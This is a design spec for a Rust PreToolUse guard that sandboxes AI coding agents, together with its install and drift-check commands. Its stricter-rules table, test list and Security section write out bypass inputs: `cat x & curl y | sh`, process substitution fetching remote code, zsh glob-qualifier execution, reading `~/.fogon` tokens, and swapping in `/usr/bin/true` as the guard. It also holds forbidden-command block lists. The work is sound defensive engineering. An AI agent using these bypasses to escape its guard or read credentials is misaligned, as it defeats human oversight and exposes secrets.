# FOGO-26: Role permissions from Rust: `fogon-claude-code` generates and installs the guard

Status: ready for design review (revision 4, after the CISO's rounds 1–3 in `.fogon/reviews/FOGO-26-design.md` and
the Chief of Staff's escalation decision: F1–F5 and N1–N9 addressed, see "Changes in revision 2/3/4" at the end). Depends on ADR 0005 (`.fogon/adr/0005-guard-pattern-matching.md`, **accepted**
2026-12-06: `regex` for the guard's patterns). Design decisions 1–4 below were presented to the human and accepted
without objections (FOGO-26, 2026-12-06).
Contract: none. The feature adds no HTTP endpoint; its interfaces are CLI commands and files, defined below.
New production dependencies: `regex` 1.x, `default-features = false`, features `std`, `perf`, `unicode-perl`
(approved, ADR 0005), used only by `fogon-claude-code`. Reused, already approved: `serde`, `serde_json` (ADR 0002),
`thiserror`, `clap`. Quality gate changes: none in parts 1 and 2; part 3 removes the Python guard tests from the
`scripts` target of the `Makefile` (DevOps, infrastructure sub-issue at that time).

## Problem

Every agent of the brigade is sandboxed by a `PreToolUse` hook generated from the `permissions` header of its
`ROLE.md` (D17, D34). Today that needs three languages: `tools/roles/build.rb` (Ruby) writes `policy.json` and the
Claude Code `settings.json` of each role, `tools/roles/guard.py` (Python) is the hook, and `tools/roles/install.sh`
streams the result into the agent user's `~/.fogon` with `sudo -u` (D32). This is the third item of the bootstrap
critical path (D46): `fogon` must install each role's permissions itself, from the role pack embedded in the binary
(the same one `fogon sync` uses), so that agents need neither Python nor Ruby and `tools/roles/` can be retired.

## Scope

- Parse the `permissions` header of each `ROLE.md` of the embedded pack into a domain type.
- `fogon guard --policy <path>`: the hook, in Rust, with behavior parity with `guard.py` and fail-closed errors.
- `fogon permissions install`: generates `policy.json` and `settings.json` for every role and installs them, with a
  manifest, into the `.fogon` directory of the user that runs it.
- `fogon permissions check`: reports when the installed files do not match what this build would generate.
- Retiring `tools/roles/` after the human verified the Rust version on the real brigade.

## Non-goals

- Codex or Gemini permissions (only Claude Code exists today).
- Closing every known gap of the current guard: only the ones listed in "Stricter than today" are closed; the rest
  are listed in "Known gaps kept for parity" for a follow-up issue.
- Running `sudo`, switching users, or installing the `fogon` binary itself: those are the human's steps.
- Reading `factory.yaml` for the stack commands (see decision 2).
- The agent runtime (`tools/runtime/`, LaunchDaemon, `CLAUDE_CONFIG_DIR` of each Multica agent): unchanged.
- Changing `roles/*/ROLE.md` (human-owned).

## Decisions taken in this spec (reversible, no new technology)

### 1. Where the code lives (D42)

- `fogon-core`, `factory::domain`: `RolePermissions` (the parsed header) and `StackCommands` (a validated list).
  `factory::application`: `RoleDoc` gains `permissions: RolePermissions`; a pure function
  `role_policy(role, &RolePermissions, &StackCommands) -> RolePolicy` builds what the guard enforces; the port
  `PermissionsInstaller` and the use cases `install_role_permissions` / `check_role_permissions`.
- `fogon-yaml`: the embedded pack parses `permissions` from the front matter.
- `fogon-claude-code`: everything specific to Claude Code: the guard (tool names, hook event format, exit codes),
  the `policy.json` / `settings.json` formats, and the filesystem installer implementing `PermissionsInstaller`.
- `fogon-cli`: thin commands `guard`, `permissions install`, `permissions check`.

Trade-off: the guard's command and path rules are not Claude-Code-specific in principle, but today only Claude Code
uses them; they stay in the adapter until a second provider needs them.

### 2. Stack commands come from the install command, recorded in a manifest

`fogon permissions install --stack-commands node,npm,npx,cargo` (comma-separated, optional, default empty), as
`install.sh` does today. They are written to the manifest `permissions.json`, so `check` regenerates with the same
inputs without being told again.

Why not `factory.yaml`: install runs as the agent user, who cannot read the human's `factory.yaml` (it lives in the
human's private directories, D32), and the permissions of a role are per machine user, not per project (every project
on the runtime shares the role's `CLAUDE_CONFIG_DIR`). When the host runtime lands, `fogon sync` can pass the union
of the projects' stacks; the manifest format already supports it.

Validation (`StackCommands::parse`), stricter than today: each name matches `^[a-z0-9][a-z0-9._+-]{0,31}$`; empty
items and duplicates are dropped keeping order; a name is rejected with `stack command not allowed: <name>` when it
is one of the forbidden commands of the guard (`sudo su eval exec source . env printenv export declare set
typeset`), a shell (`sh bash zsh dash ksh fish csh tcsh`), `doas`, or `fogon`.

### 3. Installing into the agent user's home without the agent holding sudo

Fogón never runs `sudo` and never switches users. The human runs the binary **as the agent user**:

```sh
sudo -u fogon -H /usr/local/bin/fogon permissions install --stack-commands node,npm,npx,cargo
```

- The `fogon` binary is installed by the human at a path the agent user can execute but not modify (for example
  `sudo install -m 755 target/release/fogon /usr/local/bin/fogon`). That same file is the guard: the hook of every
  role runs it. Updating it is a human step (D46).
- `install` writes into `--dir <path>` (default `$HOME/.fogon`; must be absolute). The agent user owns its own
  directory, so no privilege is needed beyond the human's `sudo -u`.
- **Guard safety check** (new, stricter): `--guard <path>` (default: the canonical path of the running executable)
  is what the hook runs. Install refuses when the guard file, or any directory above it, is owned by the installing
  user, or is writable by others (`o+w`). A group-writable guard or ancestor (`g+w`) is also refused (`unsafe guard
  <path>: writable by group <gid>`), unless the human passes `--allow-group-writable-guard`; without `libc` the
  installer cannot tell whether the agent user is in that group (CISO N3). The flag is recorded in the manifest and
  `check` applies the same rule. Today `guard.py` lives in the agent's own `~/.fogon`, which the agent user could
  overwrite if the guard were ever bypassed. The installing user's uid is the owner of `--dir` after it is created
  (no `libc`, no `unsafe`).
- The agent cannot run the **installed** installer: `fogon` is rejected as a stack command (decision 2) and pack
  validation rejects a role whose `commands` contains `fogon` (`invalid permissions in roles/<role>/ROLE.md: fogon is
  not allowed as a command`). This does not stop an agent that has a stack command from rewriting its own files: see
  "Residual risk: the agent owns its permission files" in "Security" (CISO N1).

### 4. Drift is reported by `fogon permissions check`, run as the agent user

The issue suggests `fogon sync` or `fogon doctor`. Both run as the human, who by design cannot read the agent's
`~/.fogon` (mode `0700`, D32), and `install` must not make it readable. So the report is its own command, run the same
way as install (`sudo -u fogon -H /usr/local/bin/fogon permissions check`). It needs no `factory.yaml` and no
network. `fogon doctor` and `fogon sync` are unchanged.

### 5. Output files and formats

Layout under `<dir>` (parity with `build.rb` + `install.sh`):

```text
<dir>/                                  0700
├── permissions.json                    0600  manifest (new)
└── roles/<role>/                       0700
    ├── policy.json                     0600
    └── claude/                         0700
        └── settings.json               0600
```

`policy.json` (same keys and values as `build.rb`; pretty JSON, 2-space indent, trailing newline):

```json
{ "role": "<id>", "write": [...], "deny_write": [...], "commands": [<commands>, <stack commands if stack_commands>], "network": false }
```

`settings.json`:

```json
{
  "permissions": { "deny": [
    "Bash(sudo:*)", "Bash(gh pr merge:*)", "Bash(git push --force:*)",
    "Read(/<dir>/claude-oauth-token)", "Read(/<dir>/github-token)", "Read(~/.multica/**)", "Read(~/.ssh/**)",
    "Edit(<g>)", "Write(<g>)"   (for each deny_write glob g, in order),
    "WebFetch", "WebSearch"     (only when network is false)
  ] },
  "hooks": { "PreToolUse": [ { "matcher": "*", "hooks": [ { "type": "command",
    "command": "<guard> guard --policy <dir>/roles/<role>/policy.json" } ] } ] }
}
```

(`Read(/<dir>/...)` keeps the double slash of today, Claude Code's absolute-path form.)

`permissions.json`:

```json
{ "format": 1, "fogon_version": "0.1.0", "guard": "/usr/local/bin/fogon", "dir": "/Users/fogon/.fogon",
  "stack_commands": ["node", "npm", "npx", "cargo"], "allow_group_writable_guard": false, "roles": ["chief-of-staff", "architect", "developer", "devops", "ciso"] }
```

The hook `command` is run by Claude Code through a shell, so `<guard>` and `<dir>` must match
`^/[A-Za-z0-9/._-]+$`; otherwise install refuses (`path has characters that need quoting: <path>`). No quoting or
escaping code exists.

### 6. Writing safely

- Every file is written to a temporary file in the same directory and renamed over the target, so the guard never
  reads half a policy (and fails closed if it did).
- Install never follows a symlink inside `<dir>`: if `<dir>`, `roles/`, a role directory, `claude/` or a target file
  is a symlink, it refuses (`refusing to write through a symlink: <path>`).
- After writing, group and other permission bits are removed recursively under `<dir>` without following symlinks
  (parity with `chmod -R go-rwx`). File contents other than the generated files are never opened (tokens, Claude
  session data under `claude/`).
- Install only writes the files above. The old `<dir>/guard/guard.py` is left alone (rollback, see "Rollout").

## Behavior of the guard (`fogon guard --policy <path>`)

Claude Code runs it before every tool call with the event JSON on stdin (`tool_name`, `tool_input`, `cwd`, other
fields ignored). Allowed: exit 0, nothing printed. Blocked: exit 2, one line on stderr
`fogon policy (<role>): <reason>` (`?` when the role is unknown). Stdout is always empty.

The decision procedure is `guard.py`'s, step by step; the Developer ports it function by function:

1. `FREE_TOOLS` (`TodoWrite Task Agent ExitPlanMode ToolSearch Skill BashOutput KillShell KillBash`) and any
   `mcp__*` tool: allowed.
2. `Bash`: `check_bash` (below). `Write Edit MultiEdit NotebookEdit`: `check_write(file_path or notebook_path)`.
   `Read Grep Glob LS`: `check_read(file_path or path)`. `WebFetch WebSearch`: blocked with `network not allowed for
   this role` unless `network` is true. Any other tool: `tool not allowed: <tool>`.
3. `check_bash`, in this order (first block wins):
   1. Replace `"$MULTICA_CLI_PATH"` then `$MULTICA_CLI_PATH` with `multica`.
   2. Test the 12 forbidden patterns of `guard.py` in order on the whole string, then the new ones: `<\(`, `>\(` or
      `=\(` (zsh's `=(list)`) → `process substitution` (S13); the home-directory patterns of S15 → `reading
      credentials`; `\$\{\(` → `zsh expansion flags` and `[*?\]]\([^)\s]*(e[:'"]|\+)` → `zsh glob qualifier` (S19).
   3. **Split into segments**, textually, ignoring quotes (as today: `grep "a|b"` is unparsable), on `||`, `&&`, `;`,
      `|`, newline **and every control-operator `&`** (S12). A control-operator `&` is an `&` that is not part of
      `&&`, is not immediately preceded by `>` or `<`, and is not immediately followed by `>`. So `a & b`, `a&b` and
      `a |& b` split; `2>&1`, `>&2`, `<&3`, `&>/dev/null` and `&>>log` do not. A `|` immediately preceded by `>` is
      part of a redirection operator (`>|`, `>>|`, `&>|`, `>&|`), not a pipe, and does not split (S17).
   4. **Redirection targets** (S17): every target matched by

      ```text
      (?:\d*>>?[|!]?|&>>?[|!]?|>>?&[|!]?)\s*([^\s;&|]+)
      ```

      That is: `>`, `>>`, `N>`, `N>>`, `&>`, `&>>`, `>&`, zsh's `>>&` (append stdout and stderr, F5) and their
      zsh/bash clobber forms (`>|`, `>!`, `>>|`, `>>!`, `&>|`, `&>!`, `>&|`, `>&!`, `>>&|`, `>>&!`); `<>` (open for
      writing) is caught by its `>`. After `>&` or `>>&` (alone or with a leading `N`), a target that is `\d+`,
      `\d+-` or `-` is a file descriptor and is skipped; any other target is a file (the shell writes stdout and
      stderr to it). Targets that are exactly `/dev/null` are skipped. Every other target, in this order:
      1. one containing `$` blocks (S6, kept first so its more specific reason stays);
      2. one that does not match `^(~/)?[A-Za-z0-9_./+-]+$` blocks with `redirection target needs quoting or
         expansion` (S18): quotes, backslashes, glob characters (`*?[`), braces, `~user` and anything else the
         shell would rewrite never reach `check_write` as literal text (F4);
      3. if any segment's command (step 5 below) is `cd` or `pushd`, one that is not absolute after `~` expansion
         blocks with `redirection after a directory change` (S14);
      4. then it goes through `check_write`. When the operator ends with `!`, both `word` (zsh) and `!word` (bash,
         where `!` is part of the file name) must pass `check_write`.
   5. **Each segment**: remove redirections, split into words with POSIX `shlex` rules (error: `unparsable command`),
      drop leading `NAME=value` words; empty → next segment. Take the basename of the first word: a forbidden command
      blocks with its reason (parity: `/usr/bin/sudo` → `privilege escalation`). Then, if the first word contains `/`
      → `command path not allowed: <word>` (S16). Then a name not in `SAFE_COMMANDS ∪ policy.commands` blocks with
      `command not allowed for this role: <name>`.
4. The `git config` rule without lookahead: blocked with `changing git configuration` when there is **any**
   occurrence of `GIT + config\b` (same `GIT` prefix as today) that is not immediately followed by
   `\s+(--get|--get-all|--get-regexp|--list|-l)\b`. So `git config --get a; git config b c` is blocked.
5. `check_write(path)`: expand a leading `~` / `~/` with `$HOME`; resolve against the event `cwd` like Python's
   `realpath` (symlinks resolved for the longest existing prefix, the rest normalized lexically); outside `cwd` →
   `path outside the workspace: <path>`; candidates are the path relative to `cwd` and, if a parent directory below
   `cwd` contains `.git`, the path relative to that checkout; no candidate matches `write` → `write not allowed:
   <rel>`; any matches `deny_write` → `write denied for this role: <rel>`. Glob matching is `fnmatch` (`*` crosses
   `/`, `?`, `[...]`, `[!...]`, case-sensitive) plus "`**/x` also matches `x`".
6. `check_read(path)`: resolve the path like `check_write` (against the event `cwd`; Python used the process
   directory, which is the same directory in practice). Block with `reading credentials` when the two credential
   patterns of `guard.py` match the resolved path, or (S15) when it is `/`, the parent of `$HOME`, `$HOME` itself, or
   `$HOME/.fogon` or anything under it. Every credential location (`~/.fogon/*-token`, `~/.ssh`, `~/.multica`,
   `~/.config/gh`, `~/.claude`, `~/.netrc`) is inside `$HOME`, so a `Grep` or `Glob` rooted at an ancestor of one of
   them is refused. An empty path (the tool's default, the `cwd`) is allowed, as today. For `Glob`, the `pattern` is
   checked too (CISO N7): its literal prefix (everything before the first `*`, `?`, `[` or `{`, cut back to the last
   `/`) is joined to `path` (or the `cwd`), resolved, and goes through the same check; so
   `/Users/fogon/.fogon/*token`, `/Users/*/x` and `../../../.fogon/*` from a run directory are refused, while
   `crates/**/*.rs` is allowed.

Home-directory patterns for `Bash` (S15), tested on the whole command after step 3.1:

- `(~|\$HOME|\$\{HOME\}|/Users/[^/\s;&|'"]+|/home/[^/\s;&|'"]+)/\.fogon\b`: anything under the agent's `.fogon`
  (`cat ~/.fogon/*token`, `grep -r . ~/.fogon`).
- `(^|[\s=<>'"])(~|\$HOME|\$\{HOME\}|/Users/[^/\s;&|'"]+|/home/[^/\s;&|'"]+)/?([\s;&|'"]|$)`: the home directory
  itself as a word (`grep -r . ~`, `cd ~`, `find /Users/fogon -name '*token'`). A path below the home directory,
  such as the run directory `/Users/fogon/multica_workspaces_fogon/...`, does not match.

**The shell is zsh, the parser is not.** The agents' Bash tool runs commands with the user's shell, zsh 5.9 on the
agent machine (`$SHELL=/bin/zsh`, checked by the CISO). The guard parses a POSIX subset of shell text with regexes
and a `shlex` tokenizer; it does not implement zsh. Rule for every check: where zsh and bash read a construct
differently, **both readings must pass** (as S17 does for `>!`), and a construct the guard does not model is listed
in "Known gaps". The guard is best effort against zsh; the real controls are the agent's dedicated macOS user
(D32) and the GitHub rulesets (D40).

Python's regex semantics are kept: `\b`, `\s`, `\w` Unicode-aware (feature `unicode-perl`), `.` does not match a
newline, search anywhere in the string.

### Stricter than today (each one has its own test)

| # | Today (`guard.py`) | `fogon guard` |
| --- | --- | --- |
| S1 | Unreadable or non-JSON policy, missing `--policy`, non-JSON event, wrong types (`command` not a string, `tool_input` not an object): Python raises, exits 1, and Claude Code treats exit 1 as a non-blocking error: **the tool call runs** (the human's assistant is fixing this in `guard.py` for the current brigade; the Rust guard must block regardless of that fix) | Blocked, exit 2: `unreadable policy`, `invalid policy`, `malformed event` |
| S2 | Policy keys optional, unknown keys ignored | `role`, `write`, `deny_write`, `commands`, `network` required with their types; unknown keys → `invalid policy` |
| S3 | `FOGON_POLICY` environment variable as fallback for `--policy` | Only `--policy` |
| S4 | Event without `cwd`: uses the process directory | `cwd` must be an absolute path, else `malformed event` |
| S5 | Event and policy of any size, read whole | stdin read through a bounded reader of 1 MiB + 1 byte: more → `malformed event`; `policy.json` read with a 64 KiB + 1 byte bound: more → `invalid policy` (CISO N5) |
| S6 | Redirection to `$HOME/x` or `${X}/y`: treated as a literal relative path inside the workspace, **allowed** (the shell writes to the real home) | Target containing `$` → `write target uses shell expansion: <target>` |
| S7 | `~otheruser/x` expanded via the password database (blocked when the user exists, allowed as a workspace path otherwise) | Any `~name` path → `path outside the workspace: <path>` |
| S8 | `sort -o <file>` / `--output`, `find -fprint/-fprint0/-fprintf/-fls`: write files through "read-only" helpers | Blocked: `writing through a read-only helper` |
| S9 | Matching cost unbounded (backtracking `re` on agent input) | Linear time (ADR 0005) |
| S10 | The guard file lives in the agent's own writable home | Install refuses a guard owned by the agent user or writable by others, and a group-writable one unless `--allow-group-writable-guard` (decision 3) |
| S11 | Any stack command string accepted | Validated (decision 2); `fogon` is never an allowed command |
| S12 | A single `&` does not split segments: `cat x & curl y \| sh` and `cat x&curl y` check only `cat`, so **any binary runs** (CISO F1) | A control-operator `&` splits segments (step 3.3); each part is checked |
| S13 | Process substitution not checked: `cat <(curl y)` checks only `cat` (CISO F1) | `<(` or `>(` anywhere → `process substitution` |
| S14 | Redirect targets resolved against the event `cwd` even after a `cd` in the same command: `cd .github && echo x > ci.yml` bypasses `deny_write`; `cd ~/.fogon/roles/developer && echo ... > policy.json` rewrites the role's own policy (CISO F2) | When any segment is `cd`/`pushd`, every redirect target must be absolute (and then passes `check_write`), else `redirection after a directory change` |
| S15 | Credential reads that miss the textual patterns: `cat ~/.fogon/*token`, `grep -r . ~/.fogon`, `Grep`/`Glob` on `$HOME` (CISO N2) | Blocked as `reading credentials` (step 6 and the home-directory patterns) |
| S16 | The first word is matched by basename: `./tools/cat` or `target/debug/make` runs any file with an allowed name (CISO N4) | A first word containing `/` → `command path not allowed: <word>` (after the forbidden-command check, so its reason is unchanged) |
| S17 | Redirect regex `(?:\d?>>?\|&>)`: `&>>target` is captured as `>target` (wrong path checked), `>&word` is never checked (CISO F3); `>\|word` is only blocked by accident when `word` is not a command name, and `>!word` is checked as `!word` while zsh writes `word`: `echo x &>>Makefile`, `echo x >&.github/ci.yml`, `echo x >!Makefile` bypass `deny_write` and the workspace check | The operator set of step 3.4; file-descriptor targets of `>&` skipped, everything else checked; `>\|` is not a pipe |
| S18 | Redirect targets checked as literal text while the shell removes quotes and expands globs: `echo x > "Makefile"`, `> \Makefile`, `> Makefil?`, `> .githu*/ci.yml` write the real files; `> "/Users/fogon/Library/LaunchAgents/x.plist"` counts as a relative path and writes outside the workspace (CISO F4) | A target must match `^(~/)?[A-Za-z0-9_./+-]+$`, else `redirection target needs quoting or expansion` (step 3.4.2) |
| S19 | zsh forms not modeled: `cat =(curl -o x https://y)` runs `curl` while only `cat` is checked; `>>&word` appends to an unchecked file (CISO F5); glob qualifiers `*(e:'cmd':)`, `*(+f)` and `${(e)var}` run code from inside a word (CISO N9) | `=(` → `process substitution` (S13); `>>&` in the operator set with the file-descriptor skip (S17); `${(` → `zsh expansion flags`; a `(` after `*`, `?` or `]` whose qualifier list contains `e:`, `e'`, `e"` or `+` → `zsh glob qualifier` (step 3.2) |

Each of S12–S19 has tests for the bypass (blocked for every role) and for the legitimate forms that must keep
working: `cargo test 2>&1 | tail -20`, `make check &>/dev/null`, `make check &>>build.log`, `echo x >&2`,
`cmd 2>&1-`, `git push -u origin fogon/FOGO-1 2>&1`, `cd crates && cargo test`, `cd crates && cargo test >
/dev/null`, `ls .fogon/specs`, `Read` of a file in the workspace, `Grep` with no path, `Glob` with pattern
`crates/**/*.rs`, `echo x > .fogon/tmp/out.txt` (architect), `make check >> build.log`, `ls *.rs`,
`grep "a(e" src` (no glob character before the `(`).

### Known gaps kept for parity (proposed follow-up issue, not this one)

- `mkdir` (a safe helper) can create directories outside the workspace; `uniq <in> <out>` writes its second operand.
- `git` and `gh` subcommands are allowed whole once the command is allowed (`git apply`, `git worktree add ../x`).
- Stack commands run whatever their arguments say (`node -e`, `npm run`, a `build.rs`): see "Residual risk" in
  "Security".
- The checks are textual: they cannot follow shell variables (`H=/Users; cat $H/fogon/.fogon/x`), a bare `cd`
  (which goes home) or relative traversal (`cd ../../..`) followed by a relative read such as `grep -r . .`.
- The guard parses a POSIX subset; zsh is not implemented. S13, S17, S18 and S19 block the zsh forms found so far,
  but other zsh features that rewrite words or run code from inside one may exist and are not modeled: other glob
  qualifiers and parameter flags than the ones S19 matches (for example qualifiers built from variables), `EQUALS`
  expansion (`=cmd` becomes the path of `cmd` as an argument), aliases and functions defined in the agent's zsh
  startup files, and history expansion. The follow-up issue should consider option 2 of the CISO's round 3
  ("allow only what the guard fully understands": block any shell metacharacter outside single quotes), which closes
  this class but breaks parity and needs the human's approval.

The real boundary remains the dedicated macOS user (D32) and GitHub rulesets (D40); the guard is defense in depth
and best effort against zsh.

## Commands

| Command | Behavior | Exit |
| --- | --- | --- |
| `fogon guard --policy <path>` | Above. Reads stdin only; never reads `factory.yaml` or the state | 0 allow, 2 block (also on any error, including argument errors) |
| `fogon permissions install [--dir <abs>] [--stack-commands <list>] [--guard <abs>] [--allow-group-writable-guard]` | Validates everything first (pack, stack commands, paths, guard safety), then writes. Prints the destination, one line per written file and the hook command of one role | 0 written, 1 refused or failed (nothing half-written: validation happens before the first write; a write error names the file) |
| `fogon permissions check [--dir <abs>]` | Reads the manifest; regenerates every file with this build's pack and the manifest's inputs; compares bytes and modes; re-runs the guard safety check on the recorded guard | 0 and `ok: permissions match fogon <version>`, 1 and one line per problem |

`check` problems, one line each: `missing <path>`, `differs <path>`, `mode <path>: <octal>, expected 0600|0700`,
`unsafe guard <path>: <why>`, `manifest: <why>` (missing, unreadable, unknown `format`), `roles: installed <list>,
expected <list>`. A manifest written by another fogon version is not a problem by itself; only differing files are.

## Data model

No database change. Domain types (`fogon-core`):

- `RolePermissions { read: Vec<String>, write: Vec<String>, deny_write: Vec<String>, commands: Vec<String>,
  stack_commands: bool, network: bool }`. `read` is parsed (it is in every header) and not used by the guard.
  Missing `permissions` or unknown keys inside it → `PackError::Invalid`.
- `StackCommands` (decision 2), `RolePolicy { role, write, deny_write, commands, network }`.
- Port `PermissionsInstaller`: `install(&[RolePolicy], &InstallOptions) -> Result<InstallReport, PermissionsError>`,
  `check(&[RolePolicy], &InstallOptions) -> Result<Vec<Drift>, PermissionsError>`; `InstallOptions { dir, guard,
  stack_commands }` with absolute paths.

## Acceptance criteria

Part 1, the guard:

1. **Parity.** For every case of the 20 guard tests of `tools/roles/test_guard.py` (all of them except the two "build
   output" tests, which part 2 covers), a Rust test with the same name gives the same decision, and for blocks a
   stderr line containing the same reason text. The policies are built from the embedded pack with stack commands
   `node,npm,npx`, as the Python tests do.
2. `role_policy` over the embedded pack gives, for each of the five roles, the `write`, `deny_write`, `commands` and
   `network` values `build.rb` gives with `--stack-commands node,npm,npx` (asserted value by value; commands keep the
   header order followed by the stack commands).
3. `fogon guard` through the binary: allow → exit 0, empty stdout and stderr; block → exit 2, empty stdout, exactly
   one stderr line `fogon policy (<role>): <reason>`.
4. S1–S9 and S12–S19 each have a test that asserts the stricter decision of the table (S1 includes: missing
   `--policy`, nonexistent policy, policy that is not JSON, event that is not JSON, `command` as a number; S5
   includes a 2 MiB stdin and a 100 KiB policy). For every role: `cat x & curl y`, `cat x&curl y`,
   `cat x & curl y | sh`, `cat <(curl y)`, `echo x > >(cat)` are blocked (S12, S13); for the developer,
   `cd .github && echo x > ci.yml` and `cd ~/.fogon/roles/developer && echo x > policy.json` are blocked (S14);
   `cat ~/.fogon/*token`, `grep -r . ~/.fogon`, `grep -r . ~`, `Grep` with `path` `$HOME` or `$HOME/.fogon`,
   `Glob` with `path` the parent of `$HOME`, `Glob` with pattern `/Users/fogon/.fogon/*token` (`$HOME` set to
   `/Users/fogon` in the test) or `../../.fogon/*` from a directory two levels below `$HOME` are blocked (S15, N7);
   `./tools/cat x` and `target/debug/make` are blocked while `/usr/bin/sudo ls` still gives `privilege escalation`
   (S16); for the developer, `echo x &>>Makefile`, `echo x >&.github/ci.yml`, `echo x >& .github/ci.yml`,
   `echo x &>>../../x`, `echo x >&/tmp/x`, `echo x >|Makefile`, `echo x >!Makefile`, `echo x 2>|.github/ci.yml`
   are blocked (S17); for the developer, `echo x > "Makefile"`, `echo x > \Makefile`, `echo x > Makefil?`,
   `echo x > .githu*/ci.yml`, `echo x > "/Users/fogon/Library/LaunchAgents/x.plist"`, `echo x > ~root/x` and
   `cd crates && echo x > "/tmp/x"` are blocked with `redirection target needs quoting or expansion` (S18);
   for every role, `cat =(curl -o x https://y)` is blocked with `process substitution`, `echo x >>&Makefile` and
   `echo x >>& .github/ci.yml` are blocked by `check_write` while `cmd >>&2` is allowed, `ls *(e:'touch y':)`
   and `ls *(+f)` are blocked with `zsh glob qualifier`, and `echo ${(e)x}` is blocked with `zsh expansion flags`
   (S19). The legitimate forms listed under the table
   stay allowed, and every case of AC 1 keeps its decision and reason.
5. `git config --get a; git config b c` is blocked; `git config --get-all x`, `git config -l`, `git config --list`
   are allowed.
6. A 1 MiB command made of `git -x ` repeated is decided in under one second in a debug build.
7. Pack validation rejects a role whose header has no `permissions`, an unknown key inside it, or `fogon` in
   `commands`; the shipped pack passes.
7a. `crates/fogon-claude-code/src/lib.rs` starts with `#![forbid(unsafe_code)]`, so the crate-level rule holds even
   if the workspace lint table changes (CISO N6).

Part 2, install and check (all tests in temporary directories; never `/Users/fogon` or the real agent user):

8. `install` into an empty temp `--dir` writes exactly the files of decision 5 with modes `0700`/`0600`, and the
   settings of every role contain `Bash(sudo:*)` and a hook `"<guard> guard --policy <dir>/roles/<role>/policy.json"`
   (the two "build output" tests of `test_guard.py`); developer settings deny `Edit(.fogon/contracts/**)`.
9. The deny list of each role equals the `build.rb` list for the same inputs, in the same order.
10. Running `install` twice with the same inputs gives byte-identical files and exit 0.
11. `install` refuses, writing nothing, when: a stack command is invalid (each rule of decision 2); `--dir` or
    `--guard` is relative or has characters outside `[A-Za-z0-9/._-]`; the guard is owned by the installing user
    (the test binary itself); the guard or an ancestor is `o+w`; the guard or an ancestor is `g+w` without
    `--allow-group-writable-guard` (with the flag it installs, records `allow_group_writable_guard: true` in the
    manifest, and `check` accepts it); a symlink is in the write path.
12. A pre-existing `<dir>/claude-oauth-token` with mode `0644` keeps its content and ends with mode `0600`;
    `<dir>/roles/<role>/claude/` keeps any other file it had.
13. `check` right after `install` → exit 0. After each of: editing one `policy.json`, deleting one `settings.json`,
    `chmod 644` on one file, deleting the manifest, a manifest with `"format": 2` → exit 1 with the matching line.
14. `fogon-claude-code` spawns no process and contains no `sudo` (no `std::process` in the crate; checked by a test
    that reads the crate sources, or by review if the Developer prefers a `clippy.toml` `disallowed-methods` entry
    through DevOps).

Part 3, retirement:

15. The human has installed with `fogon permissions install` on the real brigade, `check` passes, and at least one
    issue went through a full workflow with the Rust guard (recorded in the issue by the human or the Chief of
    Staff).
16. `tools/roles/` is deleted; `make check` passes without it (the `scripts` target no longer runs it, changed by
    DevOps); `README.md`, `docs/PROGRESS.md` and the doc comment of `fogon-claude-code` no longer point to it.
    `docs/DESIGN.md` line about `tools/roles/guard.py` is the human's (D46): the Chief of Staff asks them.

## Error cases

| Case | Result |
| --- | --- |
| Pack header without `permissions` or invalid | Every command that needs the pack exits 1 (`guard` is not affected: it reads only the policy) |
| `install` without `$HOME` and without `--dir` | Exit 1: `--dir is required when HOME is not set` |
| `--dir` exists and is a file | Exit 1, nothing written |
| Disk full or permission error mid-install | Exit 1 naming the file; already renamed files stay (each is complete); a second run fixes it |
| `check` with no install | Exit 1: `manifest: missing <dir>/permissions.json` |
| Guard reads a policy being replaced | The rename is atomic: old or new policy, never half |
| `$HOME` unset when a path starts with `~` | Guard blocks: `path outside the workspace: <path>` |

## Security

- **Trust boundaries.** Agent → guard: the event is built by Claude Code from what the agent asked for; everything in
  it is hostile input (bounded size, linear matching, fail closed). Human → agent user: only through the human's
  `sudo -u`; Fogón holds no privilege. Agent user → guard binary: the agent cannot replace the binary (S10), and the
  installed `fogon` is never an allowed command. Agent user → its own permission files: **not** a boundary, see below.
- **Residual risk: the agent owns its permission files (CISO N1).** `policy.json` and `settings.json` live in the
  agent-owned `~/.fogon`. The guard's write rules keep the `Write`/`Edit` tools and shell redirections out of it (S14,
  S15), but any stack command can still rewrite them (`node -e`, a `build.rs` run by `cargo`), and in this repository
  `cargo run -p fogon-cli -- permissions install --guard /usr/bin/true` passes the S10 check (root-owned, not
  writable) and would make the hook always allow. This feature does not close that hole; the real boundaries stay the
  dedicated macOS user (D32), the account scopes and the GitHub rulesets (D40). Proposed follow-up issue: policy and
  settings files owned by root (or another user) and read-only for the agent, and a check that `--guard` is a
  `fogon` binary.
- **Inputs.** stdin event (≤ 1 MiB, bounded read); `policy.json` (≤ 64 KiB, bounded read; agent-owned, see above);
  `install`/`check` arguments (validated before any write); the embedded pack (compiled in, reviewed by the human,
  D46).
- **Secrets.** None is read, printed or written. The credential patterns of `guard.py` are kept and extended (S15).
  Install only changes the mode of token files under `<dir>`, never opens them. The hook command contains no secret.
  Consequence of S15: agents cannot read anything under `~/.fogon` through tools, including their Claude Code
  auto-memory under `~/.fogon/roles/<role>/claude/` (Claude Code loads it without a tool call; writes there were
  already blocked as outside the workspace).
- **Supply chain.** One new crate family (ADR 0005), `#![forbid(unsafe_code)]` (AC 7a), no process spawning, no
  network.
- **Hook command injection.** Paths restricted to `[A-Za-z0-9/._-]`; no shell metacharacter can reach the command
  string.

## How it is tested

- **Unit (`fogon-core`)**: `StackCommands::parse` rules; `role_policy`; the use cases with a fake
  `PermissionsInstaller` and the `FakePack`.
- **Adapter (`fogon-claude-code`)**: tokenizer (quotes, escapes, unterminated quote, trailing backslash), `fnmatch`,
  path resolution (symlinks, `..`, nonexistent tails, `~`), every guard rule, parity suite (AC 1, 2, 5), stricter
  cases (AC 4), install/check on temp dirs (AC 8–13). `fogon-yaml` is a dev-dependency for the real pack.
- **Binary (`fogon-cli/tests`)**: `fogon guard` exit codes and streams (AC 3, S1), `permissions install` and `check`
  end to end on temp dirs with `--guard` pointing to a root-owned file such as `/bin/ls` (canonicalized) for the
  success path. If the tests run as root, those cases are skipped with a printed reason.
- **E2E (human, part 3)**: install on the real brigade, `check`, one full issue.

## Rollout (human steps, between part 2 and part 3)

1. `cargo build --release`; `sudo install -m 755 target/release/fogon /usr/local/bin/fogon`.
2. `sudo -u fogon -H /usr/local/bin/fogon permissions install --stack-commands node,npm,npx,cargo`.
3. `sudo -u fogon -H /usr/local/bin/fogon permissions check`.
4. Run one issue through the whole workflow.
   Expect one visible change for the agents (CISO N8): they can no longer read anything under `~/.fogon` with their
   tools, including their Claude Code memory under `~/.fogon/roles/<role>/claude/` (Claude Code still loads
